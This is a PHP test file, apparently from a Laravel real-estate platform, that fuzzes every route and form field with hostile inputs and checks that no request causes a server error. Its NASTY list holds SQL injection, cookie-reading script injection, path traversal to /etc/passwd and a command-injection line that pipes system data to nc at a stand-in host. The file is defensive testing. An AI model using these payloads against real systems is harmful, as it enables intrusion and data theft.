<?php

declare(strict_types=1);

use App\Models\User;
use App\Modules\People\Agency;
use App\Modules\People\People;
use App\Platform\Features\Audience;
use App\Platform\Features\Features;
use App\Platform\Http\Middleware\EnsureRecentSignIn;
use App\Platform\Modules\ModuleRegistry;
use App\Platform\Roles\Role;
use Illuminate\Routing\Middleware\ThrottleRequests;
use Illuminate\Routing\Route as Door;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Http;
use Illuminate\Support\Facades\Mail;
use Illuminate\Support\Facades\Queue;
use Illuminate\Support\Facades\Route;

/** What attackers type first. */
const NASTY = [
    'sql' => "' OR 1=1; DROP TABLE users; --", 'sql in numbers' => '1) UNION SELECT password FROM users--', 'script' => '<script>alert(document.cookie)</script><img src=x onerror=alert(1)>', 'path' => '../../../../etc/passwd', 'command' => '`cat /etc/passwd`; $(id) | nc bad.test 1',
    'template' => '{{7*7}}${7*7}<%= 7*7 %>', 'broken letters' => "\xf0\x28\x8c\x28", 'nothing' => "a\0b", 'very long' => '', 'list' => [], 'deep' => [['a' => ['b' => ['c']]]], 'huge number' => '99999999999999999999999', 'minus' => -1,
];

/** @return list<string> every name that a form of ours uses */
function fieldNames(): array
{
    $found = [];

    foreach (glob(app_path('Modules/*/*.php')) ?: [] as $file) {
        preg_match_all("/'([a-z][a-z_]{1,24})(?:\\.\\*)?' => \\[(?:'(?:required|nullable|sometimes|accepted|array|string|integer|boolean)|Rule::)/", (string) file_get_contents($file), $names);
        $found = [...$found, ...$names[1]];
    }

    return array_values(array_unique($found));
}

/**
 * Every address of the site that takes something, with every nasty word in every field and in the address itself.
 * A page may refuse, and must never fall over: a 500 shows an attacker where to look.
 */
it('takes nasty words in every form without falling over', function (string $who): void {
    Mail::fake();
    Queue::fake();
    Http::fake(['*' => Http::response([], 500)]);
    $this->withoutMiddleware([ThrottleRequests::class, EnsureRecentSignIn::class]);
    $features = app(Features::class);

    foreach (app(ModuleRegistry::class)->all() as $module) {
        $module->isCore() || $features->change($module->switchKey(), Audience::Everyone, 'test');

        foreach ($module->features() as $one) {
            $features->change($one->key, Audience::Everyone, 'test');
        }
    }

    if ($who === 'hq') {
        $user = staff();
    } elseif ($who !== 'guest') {
        $user = User::factory()->create();
        $agency = Agency::query()->create(['name' => 'Bay Realty', 'owner_id' => $user->id]);
        $user->forceFill(['last_role' => (string) app(People::class)->add($user, Role::from($who), in_array($who, ['agency', 'agent'], true) ? $agency : null, 'active')->id])->save();
    }

    // Every night each role types every word. For each change three roles type a few.
    $all = getenv('NASTY_ALL') !== false;
    $fields = fieldNames();
    expect(count($fields))->toBeGreaterThan(200);
    $words = array_values(array_map(fn (mixed $one): mixed => $one === '' ? str_repeat('A', 70_000) : $one, NASTY));
    $fell = [];
    $asked = 0;

    foreach (Route::getRoutes()->getRoutes() as $at => $door) {
        /** @var Door $door */
        $method = collect($door->methods())->reject(fn (string $one): bool => in_array($one, ['HEAD', 'OPTIONS'], true))->first();

        if ($method === null || preg_match('#^(_|up$|telescope|horizon|storage|sign-out|admin/backups|admin/security/stop)#', $door->uri()) === 1) {
            continue;
        }

        foreach ($all ? array_keys($words) : ($method === 'GET' ? [1] : [6]) as $which) {
            $body = [];

            foreach ($fields as $index => $name) {
                $body[$name] = $words[($index + $which + $at) % count($words)];
            }

            // Some of the address too, as far as its own rule lets it.
            $path = (string) preg_replace_callback('/\{(\w+)\??\}/', fn (array $part): string => isset($door->wheres[$part[1]]) ? (preg_match('#^(?:'.$door->wheres[$part[1]].')$#', '999999') === 1 ? '999999' : str_repeat('a', 40)) : rawurlencode(is_string($words[$which]) ? mb_substr($words[$which], 0, 60) : '1'), $door->uri());
            // Each ask stands alone: one that broke the database does not break the next, and nothing stays.
            DB::beginTransaction();
            isset($user) ? $this->actingAs($user->fresh() ?? $user) : null;
            $answer = $method === 'GET' ? $this->call('GET', "/{$path}", array_filter($body, fn (mixed $one): bool => ! is_string($one) || strlen($one) < 200), server: ['HTTP_ACCEPT' => 'application/json']) : $this->call($method, "/{$path}", $body, server: ['HTTP_ACCEPT' => 'application/json']);
            $asked++;
            DB::rollBack();

            if ($answer->getStatusCode() >= 500 && $answer->getStatusCode() !== 503) {
                $fell["{$method} {$door->uri()}"] = mb_substr((string) (($answer->baseResponse->exception ?? null)?->getMessage() ?? $answer->getStatusCode()), 0, 200);
            }
        }
    }

    is_string(getenv('NASTY')) && file_put_contents(getenv('NASTY'), $who.' '.$asked.' '.json_encode($fell, JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES | JSON_INVALID_UTF8_SUBSTITUTE)."\n", FILE_APPEND);
    expect($fell)->toBe([])->and($asked)->toBeGreaterThan(800);
})->with(getenv('NASTY_ALL') === false ? ['guest', 'agency', 'hq'] : ['guest', 'buyer', 'seller', 'socialiser', 'community', 'agent', 'agency', 'property-manager', 'advertiser', 'hq'])->group('slow');
